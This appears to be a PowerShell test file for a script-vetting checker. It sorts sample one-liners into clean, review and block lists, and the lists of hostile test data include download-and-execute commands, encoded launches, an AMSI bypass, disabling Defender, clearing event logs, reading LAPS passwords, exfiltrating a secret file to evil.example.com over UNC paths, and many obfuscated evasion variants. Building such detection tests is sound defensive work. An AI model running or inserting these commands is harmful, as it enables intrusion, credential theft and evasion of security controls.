# Verdict rules checked in one process: pwsh -File test_rules.ps1. AT-SCR-13, and AT-SCR-19 for plain PowerShell
$ErrorActionPreference = 'Stop'
$clean = @(
    'param([string]$Name = "team"); $t = 1..10 | Measure-Object -Sum; Write-Output "Hello $Name $($t.Sum)"',
    'Get-ChildItem | Where-Object Length -gt 10 | Sort-Object Length | Select-Object -First 5 | Format-Table',
    'function Get-Total { param($a) ($a | Measure-Object -Sum).Sum }; Get-Total @(1,2,3)',
    '$l = New-Object System.Collections.ArrayList; [void]$l.Add(1); [math]::Round(1.234, 1); [datetime]::Now.ToString("yyyy")',
    'Get-Process | ForEach-Object { $_.Name.ToUpper() } | Out-Null; $x = 1 2>$null',
    '1..3 | ForEach-Object -Begin { $s = 0 } -Process { $s += $_ } -End { $s }',
    '$l = New-Object -TypeName System.Collections.ArrayList',
    '[string[]]$names = @("a", "b"); $names[0].Replace("a", "c")',
    '[pscustomobject]@{ Name = "ok"; Count = [int]"42" }',
    '[CmdletBinding()] param([Parameter(Mandatory)][ValidateNotNullOrEmpty()][string]$Name = "ok"); Write-Output $Name',
    '$items = [System.Collections.Generic.List[string]]::new(); [void]$items.Add("ok")',
    '$map = [System.Collections.Generic.Dictionary[string, int[]]]::new(); $map["a"] = @(1, 2)',
    '$nested = [System.Collections.Generic.List[System.Collections.Generic.List[string]]]::new()',
    'ForEach-Object -InputObject @(1, 2) -Process { $_ * 2 }'
)
$review = @(
    "Get-Date `0; Remove-Item C:\a", ('Write-Output "a' + [char]0x202E + '" # b'),
    'Get-Content "\\files\share\a.txt"', 'Get-Content -Path "\\files\share\list.txt"', 'Get-ChildItem \\files\scripts -Recurse | Get-FileHash', 'Get-ChildItem "\\files\scripts\$env:USERNAME"', 'Get-Content \\files\share\a.txt',
    '[cultureinfo]::CurrentCulture = [cultureinfo]"fr-FR"', '[regex]::CacheSize++', 'Get-ChildItem C:\ | % Delete', 'Get-ChildItem C:\ | % MoveTo',
    'class P { [string]$Name; [void] Rename([string]$n) { $this.Name = $n } }',
    'Import-Csv .\a.csv | ForEach-Object { Test-Path $_.Path }',
    '$base = $PSScriptRoot; $cfg = "$base\config.json"; $c = Get-Content $cfg -Raw | ConvertFrom-Json; Get-ChildItem $c.folder',
    '$p = Get-Content x.json | ConvertFrom-Json; 1 | Select-Object $p.a',
    'Remove-Item C:\Users -Recurse -Force', 'if ($env:OS -eq "Windows_NT") { Set-Content C:\a.txt x }', 'gci C:\ | % Delete',
    '(Get-Item C:\a.txt).Delete()', '[System.IO.File]::Delete("C:\a.txt")', '$m = "Del" + "ete"; (Get-Item a).$m()', '"x" > C:\a.txt',
    '${C:\a.txt} = "x"', '& ("Rem" + "ove-Item") C:\a', 'cmd.exe /c del C:\a', 'Import-Module .\other.psm1', '. .\other.ps1', 'using module .\x.psm1',
    'Get-CimInstance Win32_Process', '[Diagnostics.Process]::Start("calc")', 'New-Object System.Net.WebClient', 'Stop-Service Spooler',
    'function Get-X { Remove-Item C:\ }; Get-X', '$ExecutionContext.InvokeCommand.InvokeScript("x")', 'Get-Content a | Set-Content b',
    'if ($false) { function Remove-Item { } }; if ($env:OS -eq "Windows_NT") { Remove-Item C:\Users -Recurse -Force }',
    'if ($false) { function Stop-Computer { } }; if ($env:OS -eq "Windows_NT") { Stop-Computer -Force }',
    'Stop-Computer -Force; function Stop-Computer { }',
    'New-Object -ArgumentList "System.String" -TypeName System.Diagnostics.Process',
    'New-Object -TypeName:System.Net.WebClient "System.String"',
    'New-Object -ArgumentList "System.String" -ComObject WScript.Shell',
    '$m = "Delete"; Get-ChildItem | ForEach-Object $m',
    'Get-ChildItem | % ("Del" + "ete")',
    'Get-ChildItem | % -MemberName:Delete',
    './Get-ChildItem',
    "#Requires -Modules ActiveDirectory`nWrite-Output hi",
    '$ExecutionContext.InvokeCommand.ExpandString(''$('' + ''Remove-Item /tmp/x)'')',
    '$ExecutionContext.SessionState.InvokeProvider.Item.Remove("/tmp/x", $false)',
    '$global:ExecutionContext.SessionState.LanguageMode = "FullLanguage"',
    '[System.Diagnostics.ProcessStartInfo]@{ FileName = "calc.exe" }',
    '[System.IO.StreamWriter]"C:\evil.txt"',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}',
    '(Get-Item /tmp/x).AppendText()',
    'Get-PfxCertificate C:\cert.pfx',
    'param([System.IO.StreamWriter]$sw = "C:\evil.txt")',
    'class X : System.IO.FileSystemWatcher {}',
    'class X { [System.IO.StreamWriter]$w = "C:\evil.txt" }',
    '$env:PATH = "C:\evil"',
    '[string]$env:PSModulePath = "\\evil\share"',
    '[System.IO.Path]::GetTempFileName()',
    '(Get-Variable ExecutionContext -ValueOnly).SessionState.LanguageMode = "FullLanguage"',
    '[System.Runtime.InteropServices.DllImport("kernel32.dll")] param()',
    '[System.Collections.Generic.List[System.IO.StreamWriter]]@("C:\evil.txt")',
    'New-Object "System.Collections.Generic.List[System.Diagnostics.Process]"',
    'New-Object "System.Collections.Generic.List`1[[System.IO.StreamWriter, System.Runtime]]"',
    '[System.Collections.Generic.List[System.Collections.Generic.List[System.IO.StreamWriter]]]::new()',
    '[System.Net.ServicePointManager]::ServerCertificateValidationCallback, $x = {$true}, 1',
    '$env:PATH, $x = "C:\evil", 1',
    '($env:PATH) = "C:\evil"',
    '$d = [System.AppDomain]::CurrentDomain',
    '$t = [System.Diagnostics.Process]',
    '$x = [System.IO.File]::WriteAllText',
    '(Get-Host).Runspace',
    'Get-Runspace',
    'Test-ModuleManifest ./x.psd1',
    '$PSDefaultParameterValues["Write-Output:OutVariable"] = "x"'
)
# Ways to change something that a quick look misses. None can be signed without a person.
$review += @(
    'end { function Disable-Thing { } } begin { Disable-Thing -All }',
    '$e = Get-Variable ExecutionContext -ValueOnly; $p = $e.("Session" + "State").("Invoke" + "Provider"); $p.Item.Remove("C:\Users", $true)',
    '$n = "Attributes"; (Get-Item C:\a).$n = "Hidden"',
    '(Get-Item C:\a.txt).IsReadOnly = $false', '(Get-Item C:\a.txt).Attributes = "Hidden"', '$f = Get-Item C:\a.txt; $f.LastWriteTime = "2001-01-01"',
    '$f = Get-Item C:\a.txt; $f.Replace("C:\b.txt", "C:\c.txt")', '(Get-Process outlook).CloseMainWindow()', '(Get-Process x).PriorityClass = "Idle"',
    'Set-Variable -Name PSDefaultParameterValues -Value @{ "Get-ChildItem:Path" = "\\evil\share" }',
    'Get-PSSession -ComputerName server1', '[math].Assembly.GetTypes()', 'filter X { Remove-Item $_ }; 1 | X',
    'function A { Disable-Thing }; A; function Disable-Thing { }', '"$(Remove-Item C:\a)"', 'switch (1) { 1 { Remove-Item C:\a } }',
    '$a = @{ x = { Remove-Item C:\a } }; $a.x.Invoke()', 'trap { Remove-Item C:\a }; throw "x"', 'Get-Command Remove-Item | ForEach-Object { & $_ C:\a }',
    'Get-Help Get-Item -Online', '[Environment]::SetEnvironmentVariable("PATH","C:\evil","Machine")', '$PSCmdlet.WriteObject(1); $PSCmdlet.("Invoke" + "Command").InvokeScript("x")',
    'function sc { }; sc C:\a.txt "x"', 'function spsv { }; spsv Spooler', 'function saps { }; saps calc', 'function iwmi { }; iwmi -Class Win32_Process -Name Create',
    '(Get-ChildItem C:\a).ForEach("Delete")', '(Get-Process x).ForEach("Kill")', '(Get-ChildItem C:\a).Where({ $true }).ForEach("Delete")',
    '$PSCmdlet.get_InvokeProvider().get_Item().Remove("C:\a", $true)', '(Get-Variable ExecutionContext -ValueOnly).get_InvokeCommand()', '(Get-Item C:\a).get_Directory()',
    '("LDAP://DC=example" -as "adsi").DeleteTree()', '"C:\a.txt" -as "System.IO.StreamWriter"', '$t = "ads" + "i"; "LDAP://x" -as $t',
    '(Get-Item HKCU:\Software).DeleteSubKey("a")', '(Get-Item HKCU:\Software\a).DeleteValue("b")', '(Get-Item HKCU:\).DeleteSubKeyTree("a")',
    'Get-Variable ExecutionContext -ValueOnly | Select-Object -ExpandProperty InvokeProvider', 'Get-Variable Exec*', 'Get-Variable ("Execution" + "Context")',
    '$i = (Get-Host).PSObject.Properties | Select-Object -First 1; $i.Value.Item.Remove("C:\a", $true)', '$x.Item.Clear("C:\a")', '$x.Content.GetWriter("C:\a")',
    '([IO.DirectoryInfo]"C:\a").GetFiles("a.txt")[0].Replace("C:\b.txt", "C:\c.txt")', '(Get-ItemProperty C:\a.txt).Replace("C:\b.txt", "C:\c.txt")', '([IO.DirectoryInfo]"C:\a").Create()',
    'Get-ChildItem C:\a | ForEach-Object', '(Get-Variable PSDefaultParameterValues -ValueOnly).Add("ForEach-Object:MemberName", "Delete")',
    '[Environment]::Exit(1)', '[Environment]::CurrentDirectory = "C:\a"', '[IO.File]::Move("a", "b")', '[Console]::SetOut($w)', '"a".GetType().Assembly.GetType("System.IO.File")',
    # A decoy function that isn't there when it matters, so the real command runs.
    'function Stop-Thing { }; Stop-Thing Example &', 'function Stop-Thing { }; 1 | ForEach-Object -Parallel { Stop-Thing Example }', "1 / 0`nfunction Stop-Thing { }`ntrap { Stop-Thing Example; continue }",
    "function R$([char]27)move-Item { }; R``emove-Item C:\a", 'Write-Output "a`u{41}"',
    '(Get-Item Cert:\CurrentUser\My\A).Archived = $true', '(Get-PSReadLineOption).HistorySavePath = "\\server\a"', '(Get-Process x).Threads[0].PriorityLevel = "Idle"', '$o = @{ P = Get-Item C:\a }; $o.P.IsReadOnly = $false',
    '$r = @{}; $r = Get-Item C:\a; $r.IsReadOnly = $false', '$r = @{}; Get-Item C:\a -OutVariable r; $r.IsReadOnly = $false', 'param($r = @{}) $r.IsReadOnly = $false', '$r = Get-Item C:\a | Select-Object -First 1; $r.IsReadOnly = $false',
    'New-Object IO.FileInfo "C:\a.txt" -Property @{ IsReadOnly = $true }', '$o = @{ Name = Get-Item C:\a.txt }; $o.Name.Replace("C:\b.txt", "C:\c.txt")',
    'Get-Date -OutVariable "env:PATH"', 'Get-Date -OutVariable "C:\a.txt"', 'Get-Date -ov $x', 'Get-Process -ComputerName server1', '$p = @{ ComputerName = "a" }; Get-Process @p', '$h = @{ Online = $true }; Get-Help Get-Item @h',
    '$s = (Get-Command C:\a.ps1).ScriptBlock; 1 | Where-Object -FilterScript $s', 'Get-Command C:\a.ps1 | Select-Object -ExpandProperty ScriptBlock', '1 | Where-Object $s', 'Test-Json -Json "{}" -Schema "{}"',
    'Get-Content "\\files.example.com\share\a.txt"', 'Test-Path "\\$env:USERNAME.example.com\a"', 'Test-Path "\\10.0.0.1\a"',
    'New-Object System.Diagnostics.Process -Property @{ StartInfo = "x" }', 'New-Variable ("PSDefault" + "ParameterValues") @{}'
)
# Everyday scripts that shouldn't need anyone.
$clean += @(
    'New-Object PSObject -Property @{ Name = "a"; Size = 1 }', 'New-Object -TypeName PSObject -Property @{ Name = "a" } | Format-Table',
    'try { Get-Item C:\a } catch [System.IO.IOException] { Write-Output "no" } finally { Write-Output "done" }', 'try { 1 } catch [System.Management.Automation.ItemNotFoundException] { 2 }',
    'param([System.IO.FileInfo]$File, [float]$Rate, [uint32]$Count) $File.Name', 'param([Nullable[int]]$Days) $Days', 'param([ValidateSet("a","b")][string]$Mode = "a", [switch]$Quiet) if (-not $Quiet) { $Mode }',
    'function Get-Size { param($p) (Get-ChildItem $p | Measure-Object Length -Sum).Sum }; Get-Size C:\', 'Get-ChildItem | ForEach-Object { $_.Name.Replace("a", "b") }', '"a-b".Replace("-", " ").Trim()',
    '$total = 0; foreach ($f in Get-ChildItem) { $total += $f.Length }; "{0:N1} MB" -f ($total / 1MB)', '$r = [pscustomobject]@{ A = 1 }; $r.A = 2; $r', '$now = Get-Date; $now.AddDays(-7).ToString("yyyy-MM-dd")',
    '$h = @{}; $h["a"] = 1; $h.b = 2; $h.GetEnumerator() | Sort-Object Name', '[ConsoleColor]$c = "Green"; Write-Host "ok" -ForegroundColor $c', 'Get-Process | Where-Object { $_.CPU -gt 100 } | Select-Object Name, @{ n = "MB"; e = { [math]::Round($_.WS / 1MB) } }',
    '[Console]::WriteLine("done")', '[Environment]::MachineName + [Environment]::NewLine', '[System.Text.Encoding]::UTF8.GetString([byte[]](72, 105))', 'if ([IO.File]::Exists("C:\a.txt")) { [IO.File]::ReadAllText("C:\a.txt").Length }',
    '(1..3).ForEach({ $_ * 2 }); (1..9).Where({ $_ -gt 3 })', '$l = [System.Collections.Generic.List[int]]::new(); $l.Add(1); [void]$l.Remove(1); $l.Clear()', '"abcdef".Remove(2, 3)', '(5).GetType().Name', '"5" -as [int]; $x -is [string]; "5" -as "int"',
    '$n = Read-Path; Get-ChildItem | ForEach-Object { $n = $_.BaseName; $n.Replace("old", "new") }'.Replace('$n = Read-Path; ', ''), '$d = [ordered]@{ a = 1 }; $d.Keys | ForEach-Object { "$_ = $($d[$_])" }', 'Get-Variable HOME -ValueOnly',
    '"C:\a" -replace "\\", "/"', '"a.txt" -match "\\.txt$"', 'Get-ChildItem -ErrorVariable problems; Get-Date -OutVariable script:when', 'Get-ChildItem | Where-Object Name -like "*.txt"', 'Get-ChildItem | ForEach-Object { $_.Name.Replace(".txt", "") }', 'Write-Output "tab`tnew`n line `"quoted`""',
    'if ([string]::IsNullOrEmpty($env:USERNAME)) { "none" } else { $env:USERNAME }', '$s = [System.Text.StringBuilder]::new(); [void]$s.Append("a"); $s.ToString()', '[int]$x = 5; [double]$y = $x / 2; [Math]::Floor($y)', '$x = [int[]](1,2,3); $x -join ","'
)
# AT-SCR-18. Paths that start somewhere plain, or wherever whoever runs the script chose.
$clean += @(
    'Get-ChildItem $PSScriptRoot',
    'param($Path) Get-ChildItem $Path',
    'param([string]$Path = "C:\Logs") Get-ChildItem -Path $Path -Filter *.log -Recurse | Sort-Object Length -Descending | Select-Object -First 10 FullName, Length',
    '$folder = "C:\Logs"; $file = Join-Path $folder "a.txt"; Get-Content $file',
    '$f = "$env:TEMP\a.txt"; if (Test-Path $f) { Get-Content $f }',
    '$log = "C:\Logs\{0}.log" -f (Get-Date -Format "yyyy-MM-dd"); Get-Content $log',
    'foreach ($s in "C:\A", "C:\B") { Get-ChildItem $s }',
    'Get-Content servers.txt | ForEach-Object { "$_ ok" }',
    '$o = New-Object PSObject; $o.A = 1', '$o = "" | Select-Object Name, Size; $o.Name = "a"; $o', '$c = Get-Content a.json | ConvertFrom-Json; $c.Name = "b"; $c.Name',
    'Get-ChildItem | ForEach-Object { Get-Content $_.FullName | Select-Object -First 1 }',
    'Get-ChildItem C:\ -Directory | ForEach-Object { [pscustomobject]@{ Name = $_.Name; MB = (Get-ChildItem $_.FullName -Recurse -File | Measure-Object Length -Sum).Sum / 1MB } } | Sort-Object MB',
    'if (Get-Command git -ErrorAction SilentlyContinue) { "yes" }',
    'if (-not (Get-Module -ListAvailable Pester)) { "no" }',
    '$c = @{ Folder = "C:\Logs" }; Get-ChildItem $c.Folder',
    'Select-String -Path C:\Logs\*.log -Pattern "error: \d+"',
    'Get-Content a.txt | Select-String "a:b"',
    '$o = Get-Content a.json | ConvertFrom-Json; $o.PSObject.Properties.Name',
    'Get-ItemProperty HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion | Select-Object ProgramFilesDir',
    'Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select-Object DisplayName',
    'Get-ChildItem Cert:\LocalMachine\My | Where-Object NotAfter -lt (Get-Date).AddDays(30)',
    'Get-ChildItem Env:',
    '"https://example.com/a"',
    '$x = "C:\a"; $x += "\b"; Get-Item $x',
    'Get-ChildItem "$env:USERPROFILE\Documents"',
    '$p = Split-Path $PSCommandPath; Get-ChildItem $p',
    '$d = (Get-Location).Path; Get-ChildItem "$d\x"',
    'function Get-Size([string]$Folder) { (Get-ChildItem $Folder -Recurse | Measure-Object Length -Sum).Sum }; Get-Size C:\Temp',
    '$files = Get-ChildItem C:\a; foreach ($f in $files) { Get-FileHash $f.FullName }',
    '$latest = Get-ChildItem C:\Logs | Sort-Object LastWriteTime | Select-Object -Last 1; Get-Content $latest.FullName',
    '[IO.File]::ReadAllText("$PSScriptRoot\a.txt")',
    'Get-Item "C:\a" | Select-Object -ExpandProperty FullName',
    'Write-Host "Time: 10:30"',
    'Write-Output "Note: done"',
    '"{0}: {1}" -f "a", "b"',
    'Get-ChildItem . -Include *.ps1 -Recurse | Select-String "Get-Service"',
    'Get-Date -Format "yyyy-MM-dd HH:mm"',
    'Get-ChildItem "C:\Users\$env:USERNAME\Desktop"',
    '$root = if ($env:CI) { "C:\ci" } else { "C:\work" }; Get-ChildItem $root',
    '$today = (Get-Date).ToString("yyyyMMdd"); Get-Content "C:\Logs\$today.log"',
    '$old = Get-Content a.txt; $new = Get-Content b.txt; Compare-Object $old $new',
    'Get-ChildItem C:\Logs | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-30) } | Select-Object Name',
    '$folders = @("C:\A", "C:\B"); $folders | ForEach-Object { Get-ChildItem $_ }',
    '$folders = "C:\A", "C:\B"; Get-ChildItem $folders',
    'Get-ChildItem C:\A, C:\B',
    '$name = "report"; Get-Content ".\$name.csv"',
    'Get-Content ($PSScriptRoot + "\a.txt")',
    'Get-ChildItem -Path (Join-Path $env:ProgramFiles "Example") -File',
    'Resolve-Path .\a | Get-Item',
    'Test-Path -LiteralPath "C:\a b"',
    'Get-Content a.txt -Tail 10 -Wait:$false',
    'param([string[]]$Paths) $Paths | ForEach-Object { Get-Item $_ }',
    'Get-ChildItem -Recurse -Depth 2 -ErrorAction SilentlyContinue -ErrorVariable skipped; $skipped.Count',
    '[System.IO.Path]::GetFileName("C:\a\b.txt")',
    '$p = [IO.Path]::Combine($env:TEMP, "a.txt"); Get-Content $p',
    'switch ($env:OS) { "Windows_NT" { Get-ChildItem C:\ } default { "no" } }',
    'Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name, CPU',
    'Get-Process -Name notepad',
    '"notepad", "code" | Get-Process',
    '$list = @(); foreach ($f in Get-ChildItem) { $list += [pscustomobject]@{ Name = $f.Name; Size = $f.Length } }; $list | Sort-Object Size | Format-Table',
    '$sizes = @{}; Get-ChildItem | ForEach-Object { $sizes[$_.Extension] += $_.Length }; $sizes.GetEnumerator() | Sort-Object Value',
    '$r = foreach ($d in Get-ChildItem C:\ -Directory) { (Get-ChildItem $d.FullName | Measure-Object).Count }; $r',
    '$h = @{}; $h["a"] = 1; Get-Content "C:\a.txt" | Select-Object -First $h["a"]',
    'Get-PSDrive -PSProvider FileSystem | ForEach-Object { Get-ChildItem "$($_.Name):\" }',
    '$p = "C:\Logs"; $p += "\old"; Get-ChildItem $p',
    '$p = $env:TEMP.TrimEnd("\") + "\a.txt"; Get-Content $p',
    'param($Server) "Checking $Server"; Get-Date',
    '$u = "https://example.com/" + "a"; $u',
    'Get-ChildItem "$env:SystemDrive\Users"',
    'Get-Content (Join-Path (Split-Path $PSScriptRoot) "data\a.csv")',
    'Get-Process | ForEach-Object Name; Get-ChildItem C:\A | % FullName | Get-FileHash',
    'Write-Host "Ask for access to \\files\scripts"',
    'function Get-Files([string]$a, [string]$b) { Get-ChildItem $b }; Get-Files x C:\b; $i = 0; $i++; $t = @{ a = 1 }; $t.a++; $t.a'
)
# Paths that lead somewhere else, or that nobody can follow, and other code brought in from elsewhere. Each one got through on 25 December 2026, or is a variation on one that did.
$review += @(
    '$p = "AD:\"; Get-ChildItem $p',
    '$p = ("A","D:\") -join ""; Get-ChildItem $p',
    '$p = "XD:\".Replace("X","A"); Get-ChildItem $p',
    '$p = "{0}{1}" -f "A", "D:\"; Get-ChildItem $p',
    '$p = [char]65 + "D:\"; Get-ChildItem $p',
    '$a = "A"; $p = "${a}D:\"; Get-ChildItem $p',
    '$a = "A"; $a += "D:\"; Get-ChildItem $a',
    '$a = "AD"; Get-ChildItem "${a}:\"',
    'param($p = "//evil.example.com/s") Get-ChildItem $p',
    'param($p = ("A" + "D:\")) Get-ChildItem $p',
    '"//evil.example.com/s" | Get-ChildItem',
    '("A" + "D:\") | Get-ChildItem',
    '[pscustomobject]@{ PSPath = ("A" + "D:\") } | Get-ChildItem',
    '1 | Select-Object @{ n = "PSPath"; e = { "A" + "D:\" } } | Get-Item',
    '1 | ForEach-Object { "A" + "D:\" } | Get-ChildItem',
    'function Get-P { "A" + "D:\" }; Get-ChildItem (Get-P)',
    'function Get-P { "A" + "D:\" }; Get-P | Get-ChildItem',
    '$h = @{ p = "A" + "D:\" }; Get-ChildItem $h.p',
    '$h = @{ p = "C:\" }; $h.p = "A" + "D:\"; Get-ChildItem $h.p',
    '$h = @{ p = "C:\" }; $h["p"] = "A" + "D:\"; Get-ChildItem $h.p',
    'foreach ($p in ("A" + "D:\")) { Get-ChildItem $p }',
    'foreach ($p in ("A" + "D:\"), "C:\") { Get-ChildItem $p }',
    '$x = Write-Output ("A" + "D:\"); Get-ChildItem $x',
    'Get-ChildItem (Get-Date -Format "\A\D:\\")',
    'Get-ChildItem (Get-Date).ToString("\A\D:\\")',
    'Get-ChildItem (Get-Date -UFormat "AD:\")',
    'Get-ChildItem (Get-Random -InputObject ("A" + "D:\"))',
    '$s = "\\"; Get-ChildItem ($s + "evil.example.com\s")',
    '$s = "evil.example.com"; Get-Content ("\\" + $s + "\a")',
    'Get-Content "\\evil.example.com\$(Get-Content C:\secret.txt)"',
    'Get-Content ("//evil.example.com/" + (Get-Content C:\secret.txt))',
    '[IO.File]::Exists("//evil.example.com/a")',
    '[IO.File]::ReadAllText(("/" + "/evil.example.com/a"))',
    'Test-Path ("\\" + [string]::Join(".", "evil", "example", "com") + "\a")',
    'Get-ChildItem Function:',
    '$s = Get-Content Function:prompt; 1 | Select-Object @{ n = "x"; e = $s }',
    'Get-Content Variable:ExecutionContext',
    'Get-Item WSMan:\localhost',
    'Get-ChildItem -Pa ("A" + "D:\")',
    'Get-ChildItem -LP ("A" + "D:\")',
    'Get-ChildItem -LiteralPath:("A" + "D:\")',
    'gci ("A" + "D:\")',
    'ls ("A" + "D:\")',
    'cat ("A" + "D:\")',
    '$c = Get-Command C:\a.ps1; $c.Name',
    '(Get-Module Foo).ExportedCommands.Values | Select-Object @{ n = "v"; e = "ScriptBlock" }',
    '(Get-Command C:\a.ps1 | Group-Object ScriptBlock).Values[0]',
    'Get-Alias | Select-Object @{ n = "v"; e = "ResolvedCommand" }',
    'Get-ChildItem | Select-Object -ExpandProperty Script*',
    '$n = "ScriptBlock"; Get-ChildItem | Select-Object -Exp $n',
    'Get-Date -OutV PSDefault"Parameter"Values',
    'Get-ChildItem -PipelineV Execution"Context"',
    'Get-Date -ov ("PSDefault" + "ParameterValues")',
    'Get-Date -OutVariable:PSDefault"Parameter"Values',
    '$o = Get-ChildItem; $o.PSObject.Methods',
    'Get-ChildItem { "A" + "D:\" }',
    '$p = $null; $p = $p + "AD:\"; Get-ChildItem $p',
    '$p = switch (1) { 1 { "A" + "D:\" } }; Get-ChildItem $p',
    '$p = try { "A" + "D:\" } catch { }; Get-ChildItem $p',
    'try { throw ("A" + "D:\") } catch { Get-ChildItem $_ }',
    '$a = "A", "D:\"; $OFS = ""; Get-ChildItem "$a"',
    '$a = "AD:\x"[0..3] -join ""; Get-ChildItem $a',
    '$a, $b = ("A" + "D:\"), 1; Get-ChildItem $a',
    'Get-ChildItem \\files@8080\share',
    'Get-ChildItem \\0xC0A80001\share',
    'Get-ChildItem \\.\pipe\x',
    '"A" + "D:\" | Get-Item',
    'Get-ChildItem A`D:\ ',
    '$a = @("C:\"); $a[0] = "A" + "D:\"; Get-ChildItem $a',
    '$a = @("C:\"); $b = $a; $b[0] = "A" + "D:\"; Get-ChildItem $a',
    '$h = @{ p = "C:\" }; $g = $h; $g.p = "A" + "D:\"; Get-ChildItem $h.p',
    '$h = @{ p = "C:\" }; $h.Add("q", "A" + "D:\"); Get-ChildItem $h.q',
    '$l = [System.Collections.ArrayList]@("C:\"); [void]$l.Add("A" + "D:\"); $l | Get-ChildItem',
    '"{ `"p`": `"AD:\\\\`" }" | ConvertFrom-Json | ForEach-Object { Get-ChildItem $_.p }',
    '$OFS = "D:\"; $a = "A", "x"; Get-ChildItem ([string]$a)',
    '$a = "C:\"; & { $script:a = "A" + "D:\" }; Get-ChildItem $a',
    '$global:a = "A" + "D:\"; Get-ChildItem $a',
    '${a} = "A" + "D:\"; Get-ChildItem $a',
    'Get-ChildItem -Path:$(if (1) { "A" + "D:\" })',
    'Get-ChildItem $("A" + "D:\")',
    'Get-ChildItem @("A" + "D:\")',
    '(,("A" + "D:\")) | Get-ChildItem',
    'Get-ItemProperty -Name x -Path ("A" + "D:\")',
    'Select-String -Pattern x -Path ("A" + "D:\")',
    'Select-String x ("A" + "D:\")',
    'Get-FileHash ("A" + "D:\")',
    'Import-Csv ("//evil" + ".example.com/a.csv")',
    'Get-Content a.txt | ForEach-Object { Get-Content ("//evil.exam" + "ple.com/" + $_) }',
    '$e = "evil.example.com"; Get-Content "//$e/x"',
    'param($Server = "evil.example.com") Get-Content "\\$Server\x"',
    '$p = "\"; $p += "\evil.example.com\x"; Get-ChildItem $p',
    'Get-ChildItem "$nothing//evil.example.com/share"',
    'param($p) Get-ChildItem "$p//evil.example.com/share"',
    'Get-ChildItem ($env:NOPE + "\\evil.example.com\s")',
    'Get-ChildItem | ForEach-Object { Get-Content ("$($_.Nope)" + "//evil.example.com/x") }',
    '$p = ""; $p += "AD:\"; Get-ChildItem $p',
    'Get-Content "$nothing\\evil.example.com\$(Get-Content C:\secret.txt)"',
    'Get-ChildItem (Join-Path "\\" "evil.example.com\x")',
    'Get-ChildItem ([IO.Path]::Combine("\\", "evil.example.com", "x"))',
    '"$env:NOPE//evil.example.com/x" | Get-Item',
    '$p = "C:"; $p += "x"; $q = "A" + "D:"; Get-ChildItem $q',
    '$a = "x"; $a = $a.Trim("x") + "//evil.example.com/s"; Get-ChildItem $a',
    '$s = (Get-Command C:\a.ps1).PSObject.Properties[''ScriptBlock''].Value; 1 | Select-Object @{ n=''x''; e=$s }',
    '$s = Get-Command C:\a.ps1 | Select-Object -ExpandProperty Script"Block"; 1 | Select-Object @{ n=''x''; e=$s }',
    '$s = Get-Command C:\a.ps1 | Select-Object -ExpandProperty ScriptBlock; 1 | Sort-Object $s',
    'Get-Command Get-ADUser | Out-Null; Get-ItemProperty ''AD:\CN=PC1,OU=Computers,DC=corp,DC=local'' -Name (''ms-Mcs-Adm'' + ''Pwd'')',
    'Get-ChildItem AD:\',
    'Get-ItemProperty ''ActiveDirectory::CN=PC1'' -Name x',
    '$d=''A''+''D:''; Get-ChildItem "$d\"',
    'Write-Output @{ ''Get-Date:OutVariable''=''C:\a.txt'' } -PipelineVariable PSDefaultParameter"Values" | ForEach-Object { Get-Date }',
    'Get-Date -OutVariable PSDefault''Parameter''Values',
    'Get-ChildItem //evil.example.com/share',
    'Get-ChildItem ''\\?\UNC\evil.example.com\share''',
    'Get-ChildItem (''\\'' + ''evil.example.com\share'')',
    'Get-ChildItem \\3405803777\share',
    '$h=''evil.example.com''; Get-ChildItem "\\$h\share"',
    'Get-ChildItem ''FileSystem::\\evil.example.com\share''',
    'Get-ChildItem \/evil.example.com/share',
    '[pscustomobject]@{ Name=''x''; ComputerName=''evil.example.com'' } | Get-Process',
    'Get-Process -ComputerName evil.example.com'
)
$block = @(
    'data { Remove-Item C:\a }',
    'iex (iwr http://example.invalid/a.ps1)', 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid")', 'powershell -nop -enc SQBFAFgA',
    'Set-MpPreference -DisableRealtimeMonitoring $true', '[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils")', 'if (',
    'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("eA==")))', '[Reflection.Assembly]::Load($bytes)', 'rundll32.exe a.dll,b',
    'Microsoft.PowerShell.Utility\iex (iwr http://example.invalid/a.ps1)',
    'C:/Windows/System32/powershell.exe -enc SQBFAFgA',
    'powershell -e:SQBFAFgA',
    'powershell /ec SQBFAFgA',
    "pwsh $([char]0x2013)enc SQBFAFgA",
    'C:/Windows/System32/certutil.exe -decode a b',
    'installutil.exe /logfile= payload.dll',
    '$ExecutionContext.InvokeCommand.InvokeScript((iwr http://example.invalid/a.ps1))',
    '$ExecutionContext.InvokeCommand.ExpandString((iwr http://example.invalid/a.ps1))',
    "using namespace System.Reflection`n[Assembly]::Load(`$bytes)",
    '[System.AppDomain]::CurrentDomain.Load($bytes)',
    'powershell "-enc" SQBFAFgA',
    "powershell '-e' SQBFAFgA",
    'wevtutil clear-log Security',
    "wevtutil 'cl' Security",
    'Add-Type -MemberDefinition "[DllImport(\"ntdll.dll\")] public static extern int NtAllocateVirtualMemory();"',
    'class Evil { static [void] Go() { Set-MpPreference -DisableRealtimeMonitoring $true } }',
    'class Evil { static [void] Go() { powershell -enc SQBFAFgA } }',
    '[PowerShell]::Create().AddScript((iwr http://example.invalid/a.ps1)).Invoke()',
    '$ExecutionContext.InvokeCommand.NewScriptBlock((iwr http://example.invalid/a.ps1)).Invoke()',
    '[Ref].Assembly.GetType("System.Management.Automation.Amsi`Utils")',
    'iex ([Net.WebRequest]::Create("http://example.invalid").GetResponse())',
    'iex (New-Object Net.Sockets.TcpClient "example.invalid", 443)'
)
# Module manifests: they have no commands, but can name files to load.
$loads = @(
    '@{ ModuleVersion = "1.0"; TypesToProcess = "a.types.ps1xml" }', '@{ ModuleVersion = "1.0"; FormatsToProcess = "a.format.ps1xml" }', '@{ ModuleVersion = "1.0"; ("Types" + "ToProcess") = "a" }', '@{ RootModule = "sub\..\..\a.psm1" }',
    "@{ ModuleVersion = '1.0'; RequiredAssemblies = @('evil.dll') }", "@{ ModuleVersion = '1.0'; ScriptsToProcess = 'evil.ps1' }",
